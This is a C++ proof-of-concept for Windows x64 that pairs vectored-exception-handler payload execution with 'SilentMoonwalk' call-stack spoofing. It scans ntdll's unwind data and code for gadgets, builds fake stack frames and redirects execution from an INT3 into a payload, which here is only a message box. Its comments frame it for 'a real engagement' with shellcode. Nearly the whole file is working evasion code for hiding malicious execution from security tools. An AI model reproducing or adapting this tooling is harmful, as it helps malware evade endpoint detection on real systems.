/*
 * veh_moonwalk_poc.cpp
 *
 * PoC: VEH Shellcode Execution + SilentMoonwalk Call Stack Spoofing
 * Payload: MessageBoxA
 * Target:  Windows x64 (MSVC / cl.exe)
 *
 * Build:
 *   cl /O2 /EHsc veh_moonwalk_poc.cpp moonwalk_trampoline.asm
 *   (or without the .asm if you skip the real asm trampoline)
 *
 * Techniques:
 *   1. VEH  — register a vectored handler, trigger INT3, redirect RIP to payload
 *   2. SilentMoonwalk — scan .pdata for gadget frames, construct fake call chain,
 *      JMP [RBX] desynchronizes real execution from unwinder simulation
 */

#include <Windows.h>
#include <winternl.h>
#include <DbgHelp.h>
#include <iostream>
#pragma comment(lib, "dbghelp.lib")
#include <vector>
#include <cstdint>
#include <cstring>

// ══════════════════════════════════════════════════════════════════════════════
// Unwind structures (subset not fully exposed in SDK headers)
// ══════════════════════════════════════════════════════════════════════════════

#define UWOP_PUSH_NONVOL 0   // push reg
#define UWOP_ALLOC_LARGE 1   // sub rsp, N  (N large)
#define UWOP_ALLOC_SMALL 2   // sub rsp, N  (N <= 128)
#define UWOP_SET_FPREG   3   // lea rbp, [rsp + offset*16]
#define UWOP_SAVE_NONVOL 4   // mov [rsp+off], reg

#define REG_RAX 0
#define REG_RCX 1
#define REG_RDX 2
#define REG_RBX 3
#define REG_RSP 4
#define REG_RBP 5
#define REG_RSI 6
#define REG_RDI 7

#pragma pack(push, 1)
typedef struct _MY_UNWIND_CODE {
    BYTE CodeOffset;
    BYTE UnwindOp : 4;
    BYTE OpInfo   : 4;
} MY_UNWIND_CODE;

typedef struct _MY_UNWIND_INFO {
    BYTE Version       : 3;
    BYTE Flags         : 5;
    BYTE SizeOfProlog;
    BYTE CountOfCodes;
    BYTE FrameRegister : 4;   // 0 = no frame reg; 5 = RBP
    BYTE FrameOffset   : 4;   // offset = FrameOffset * 16
    MY_UNWIND_CODE UnwindCode[1];
} MY_UNWIND_INFO;
#pragma pack(pop)

// ══════════════════════════════════════════════════════════════════════════════
// SilentMoonwalk context
//
// We need 4 things from the target module (.pdata / .text):
//
//  gadgetSetFpReg  — any function whose UNWIND_INFO uses UWOP_SET_FPREG.
//                    During unwinding, the OS will treat FrameOffset as the
//                    RSP displacement and restore RSP from RBP — meaning we can
//                    plant an arbitrary RSP by writing the right value at the
//                    right stack slot.
//
//  gadgetPushRbp   — any function whose UNWIND_INFO has UWOP_PUSH_NONVOL(RBP).
//                    Unwinder will pop RBP from the stack at this frame.  We
//                    control that slot → we control the propagated RBP.
//
//  gadgetJmpRbx    — bytes FF 23 (jmp qword ptr [rbx]) somewhere in .text.
//                    We plant its address as a "return address" on the fake
//                    stack.  Real execution jumps through RBX to the payload;
//                    the unwinder never executes — it just simulates the
//                    UNWIND_CODEs and climbs to the frame above.
//
//  gadgetAddRsp    — bytes 48 83 C4 ?? C3 (add rsp, N; ret) — used to bridge
//                    the fake frames and conceal the jmp gadget address from
//                    the unwinder's perspective.
// ══════════════════════════════════════════════════════════════════════════════
struct MoonwalkCtx {
    ULONG64 gadgetSetFpReg;   // VA of function body with SET_FPREG
    ULONG64 gadgetPushRbp;    // VA of function body with PUSH_NONVOL(RBP)
    ULONG64 gadgetJmpRbx;     // VA of "FF 23" sequence
    ULONG64 gadgetAddRsp;     // VA of "48 83 C4 ?? C3" sequence
    ULONG64 addRspDelta;      // the ?? byte (delta)
    ULONG64 realTarget;       // payload VA
};

// ══════════════════════════════════════════════════════════════════════════════
// Gadget scanner helpers
// ══════════════════════════════════════════════════════════════════════════════

static IMAGE_NT_HEADERS64* GetNtHeaders(ULONG64 base) {
    auto* dos = (IMAGE_DOS_HEADER*)base;
    return (IMAGE_NT_HEADERS64*)(base + dos->e_lfanew);
}

// Return VA of first function in .pdata that has UWOP_SET_FPREG and uses RBP
static ULONG64 FindSetFpReg(ULONG64 modBase) {
    auto* nt  = GetNtHeaders(modBase);
    auto& dir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION];
    if (!dir.VirtualAddress || !dir.Size) return 0;

    auto* rf    = (RUNTIME_FUNCTION*)(modBase + dir.VirtualAddress);
    DWORD count = dir.Size / sizeof(RUNTIME_FUNCTION);

    for (DWORD i = 0; i < count; i++) {
        auto* ui = (MY_UNWIND_INFO*)(modBase + rf[i].UnwindData);
        if (ui->FrameRegister != REG_RBP) continue;
        for (int j = 0; j < ui->CountOfCodes; j++) {
            if (ui->UnwindCode[j].UnwindOp == UWOP_SET_FPREG)
                return modBase + rf[i].BeginAddress;
        }
    }
    return 0;
}

// Return VA of first function with UWOP_PUSH_NONVOL(RBP)
static ULONG64 FindPushRbp(ULONG64 modBase) {
    auto* nt  = GetNtHeaders(modBase);
    auto& dir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION];
    if (!dir.VirtualAddress || !dir.Size) return 0;

    auto* rf    = (RUNTIME_FUNCTION*)(modBase + dir.VirtualAddress);
    DWORD count = dir.Size / sizeof(RUNTIME_FUNCTION);

    for (DWORD i = 0; i < count; i++) {
        auto* ui = (MY_UNWIND_INFO*)(modBase + rf[i].UnwindData);
        for (int j = 0; j < ui->CountOfCodes; j++) {
            if (ui->UnwindCode[j].UnwindOp == UWOP_PUSH_NONVOL &&
                ui->UnwindCode[j].OpInfo   == REG_RBP)
                return modBase + rf[i].BeginAddress;
        }
    }
    return 0;
}

// Scan .text for: FF 23 (jmp qword ptr [rbx])
static ULONG64 FindJmpRbx(ULONG64 modBase) {
    auto* nt  = GetNtHeaders(modBase);
    auto* sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, sec++) {
        if (memcmp(sec->Name, ".text", 5) != 0) continue;
        auto* p = (BYTE*)(modBase + sec->VirtualAddress);
        for (DWORD j = 0; j + 1 < sec->Misc.VirtualSize; j++) {
            if (p[j] == 0xFF && p[j+1] == 0x23)
                return (ULONG64)&p[j];
        }
    }
    return 0;
}

// Scan .text for: 48 83 C4 ?? C3  (add rsp, N; ret)  — N must be 16-byte aligned
static ULONG64 FindAddRspRet(ULONG64 modBase, ULONG64* outDelta) {
    auto* nt  = GetNtHeaders(modBase);
    auto* sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, sec++) {
        if (memcmp(sec->Name, ".text", 5) != 0) continue;
        auto* p = (BYTE*)(modBase + sec->VirtualAddress);
        for (DWORD j = 0; j + 4 < sec->Misc.VirtualSize; j++) {
            if (p[j]   == 0x48 && p[j+1] == 0x83 &&
                p[j+2] == 0xC4 && (p[j+3] & 0x0F) == 0 && // 16-aligned
                p[j+4] == 0xC3) {
                if (outDelta) *outDelta = p[j+3];
                return (ULONG64)&p[j];
            }
        }
    }
    return 0;
}

// ══════════════════════════════════════════════════════════════════════════════
// MoonwalkSpoof  — the assembly trampoline
//
// This MUST live in a .asm file (MASM) because MSVC x64 forbids inline asm.
// The function is declared extern "C" and linked from moonwalk_trampoline.asm.
//
// What the asm does (see moonwalk_trampoline.asm for the real code):
//
//   1.  Save callee-saved regs that we'll clobber
//   2.  Load realTarget into RBX (jmp [rbx] will use it)
//   3.  Compute how much stack we need for the fake frame chain
//   4.  Carve out that space (sub rsp, N)
//   5.  Write fake return addresses and RBP values at the right offsets:
//
//         [rsp + 0x00]   ← ret addr for gadgetSetFpReg frame
//         [rsp + 0x08]   ← fake RBP (SET_FPREG frame reads this as RBP)
//         [rsp + 0x10]   ← ret addr for gadgetPushRbp frame
//         [rsp + 0x18]   ← fake RBP slot (PUSH_NONVOL(RBP) restores here)
//         [rsp + 0x20]   ← ret addr for gadgetAddRsp frame (hides JmpRbx)
//         [rsp + 0x28]   ← padding / alignment
//         ...
//         [rsp + N-0x08] ← ret addr = gadgetJmpRbx
//
//   6.  jmp gadgetJmpRbx
//           → FF 23 → jmp qword ptr [rbx] → realTarget (payload)
//
// Unwinder's perspective (walking from realTarget upward):
//   realTarget → gadgetJmpRbx → gadgetAddRsp → gadgetPushRbp → gadgetSetFpReg
//   All of these are legit addresses inside ntdll — looks like normal code.
//
// Reality:
//   Execution jumped straight from MoonwalkSpoof into realTarget via JMP [RBX].
//   The fake frames were never executed — they only exist as data on the stack.
// ══════════════════════════════════════════════════════════════════════════════
extern "C" void MoonwalkSpoof(MoonwalkCtx* ctx);

// Fallback (no asm): call target directly — demonstrates VEH, not stack spoof
static void MoonwalkSpoofFallback(MoonwalkCtx* ctx) {
    std::cout << "[!] ASM trampoline not linked — calling payload directly\n";
    ((void(*)())ctx->realTarget)();
}

// ══════════════════════════════════════════════════════════════════════════════
// VEH state + handler
// ══════════════════════════════════════════════════════════════════════════════
static PVOID  g_payload     = nullptr;
static bool   g_vehFired    = false;

static LONG NTAPI VEHHandler(PEXCEPTION_POINTERS ep) {
    // Only handle first INT3 that we triggered
    if (ep->ExceptionRecord->ExceptionCode != EXCEPTION_BREAKPOINT) return EXCEPTION_CONTINUE_SEARCH;
    if (g_vehFired) return EXCEPTION_CONTINUE_SEARCH;

    g_vehFired = true;
    std::cout << "[VEH] Caught INT3 at 0x" << std::hex << ep->ContextRecord->Rip << "\n";
    std::cout << "[VEH] Redirecting RIP → 0x" << (ULONG64)g_payload << "\n";

    // Simulate a CALL instruction: push return address (instruction after INT3)
    // so that (a) RSP is 8-mod-16 aligned as the x64 ABI requires at function
    // entry, and (b) Payload() can RET back to main after the __debugbreak().
    ep->ContextRecord->Rsp -= 8;
    *(ULONG64*)(ep->ContextRecord->Rsp) = ep->ContextRecord->Rip + 1; // skip 0xCC

    ep->ContextRecord->Rip = (ULONG64)g_payload;

    return EXCEPTION_CONTINUE_EXECUTION;
}

// ══════════════════════════════════════════════════════════════════════════════
// Payload (the "shellcode")
//
// In a real engagement this would be raw PIC bytecode in RWX memory.
// Here it's a C function that resolves MessageBoxA at runtime (same logic,
// cleaner to read).  We'll point g_payload at this function's address —
// VEH redirects RIP here after catching the INT3.
// ══════════════════════════════════════════════════════════════════════════════
static void DumpCallStack(const char* label) {
    void* frames[32];
    USHORT count = RtlCaptureStackBackTrace(0, 32, frames, nullptr);

    HANDLE hProc = GetCurrentProcess();
    SymInitialize(hProc, nullptr, TRUE);

    std::cout << "\n  [CallStack: " << label << "] (" << std::dec << count << " frames)\n";
    for (USHORT i = 0; i < count; i++) {
        char buf[sizeof(SYMBOL_INFO) + 256];
        auto* sym   = (SYMBOL_INFO*)buf;
        sym->SizeOfStruct = sizeof(SYMBOL_INFO);
        sym->MaxNameLen    = 255;

        DWORD64 displacement = 0;
        ULONG64 addr = (ULONG64)frames[i];

        HMODULE hMod = nullptr;
        GetModuleHandleExA(GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS,
                           (LPCSTR)addr, &hMod);
        char modName[MAX_PATH] = "???";
        if (hMod) GetModuleFileNameA(hMod, modName, MAX_PATH);

        // Strip path, keep just filename
        const char* baseName = strrchr(modName, '\\');
        baseName = baseName ? baseName + 1 : modName;

        if (SymFromAddr(hProc, addr, &displacement, sym))
            std::cout << "    " << std::dec << i << ": 0x" << std::hex << addr
                      << "  " << baseName << "!" << sym->Name << "+0x" << displacement << "\n";
        else
            std::cout << "    " << std::dec << i << ": 0x" << std::hex << addr
                      << "  " << baseName << "+0x" << (addr - (ULONG64)hMod) << "\n";
    }
    SymCleanup(hProc);
    std::cout << "\n";
}

__declspec(noinline) void Payload() {
    DumpCallStack("inside Payload");

    HMODULE hU32  = LoadLibraryA("user32.dll");
    if (!hU32) return;

    auto pMsgBox = (int(WINAPI*)(HWND, LPCSTR, LPCSTR, UINT))
                    GetProcAddress(hU32, "MessageBoxA");
    if (pMsgBox)
        pMsgBox(nullptr,
                "VEH + SilentMoonwalk\n\nCall stack spoofed via .pdata gadgets.\nPayload triggered through VEH INT3.",
                "0wned",
                MB_OK | MB_ICONWARNING);
}

// ══════════════════════════════════════════════════════════════════════════════
// main
// ══════════════════════════════════════════════════════════════════════════════
int main() {
    std::cout << "=== VEH + SilentMoonwalk PoC ===\n\n";

    // ── 1. Set payload pointer ──────────────────────────────────────────────
    g_payload = (PVOID)Payload;
    std::cout << "[*] Payload VA: 0x" << std::hex << (ULONG64)g_payload << "\n";

    // ── 2. Scan ntdll for SilentMoonwalk gadgets ───────────────────────────
    ULONG64 ntdllBase = (ULONG64)GetModuleHandleA("ntdll.dll");
    std::cout << "[*] ntdll base: 0x" << ntdllBase << "\n\n";

    MoonwalkCtx ctx = {};
    ctx.realTarget     = (ULONG64)g_payload;
    ctx.gadgetSetFpReg = FindSetFpReg(ntdllBase);
    ctx.gadgetPushRbp  = FindPushRbp(ntdllBase);
    ctx.gadgetJmpRbx   = FindJmpRbx(ntdllBase);
    ctx.gadgetAddRsp   = FindAddRspRet(ntdllBase, &ctx.addRspDelta);

    std::cout << "[Gadgets]\n";
    std::cout << "  SET_FP_REG function : 0x" << ctx.gadgetSetFpReg << "\n";
    std::cout << "  PUSH_NONVOL(RBP) fn : 0x" << ctx.gadgetPushRbp  << "\n";
    std::cout << "  jmp [rbx]           : 0x" << ctx.gadgetJmpRbx   << "\n";
    std::cout << "  add rsp, 0x" << ctx.addRspDelta << "; ret : 0x" << ctx.gadgetAddRsp << "\n\n";

    bool gadgetsOk = ctx.gadgetSetFpReg && ctx.gadgetPushRbp &&
                     ctx.gadgetJmpRbx   && ctx.gadgetAddRsp;
    if (!gadgetsOk)
        std::cout << "[!] Some gadgets not found — stack spoof will be skipped\n\n";

    // ── 3. Register VEH ────────────────────────────────────────────────────
    PVOID hVEH = AddVectoredExceptionHandler(1 /*first*/, VEHHandler);
    std::cout << "[*] VEH registered\n";

    // ── 4. Trigger INT3 — VEH catches it, redirects RIP to Payload ─────────
    std::cout << "[*] Triggering INT3...\n";
    __debugbreak();
    // Execution resumes here after Payload() returns (VEH set RIP = Payload,
    // RSP was untouched, so when Payload rets it lands at our next instruction)

    std::cout << std::dec << "\n[*] VEH path complete.\n\n";

    // ── 5. Demonstrate MoonwalkSpoof (second execution path) ───────────────
    // In a real scenario you'd use MoonwalkSpoof() INSTEAD of VEH, not after.
    // Here we show both paths sequentially for clarity.
    std::cout << "[*] Now calling via MoonwalkSpoof (stack spoofed path)...\n";
    g_vehFired = true; // prevent VEH from intercepting again

    if (gadgetsOk) {
#ifdef _MOONWALK_ASM_LINKED
        MoonwalkSpoof(&ctx);
#else
        MoonwalkSpoofFallback(&ctx);
#endif
    } else {
        MoonwalkSpoofFallback(&ctx);
    }

    // ── 6. Cleanup ─────────────────────────────────────────────────────────
    RemoveVectoredExceptionHandler(hVEH);
    std::cout << "[+] Done.\n";
    return 0;
}
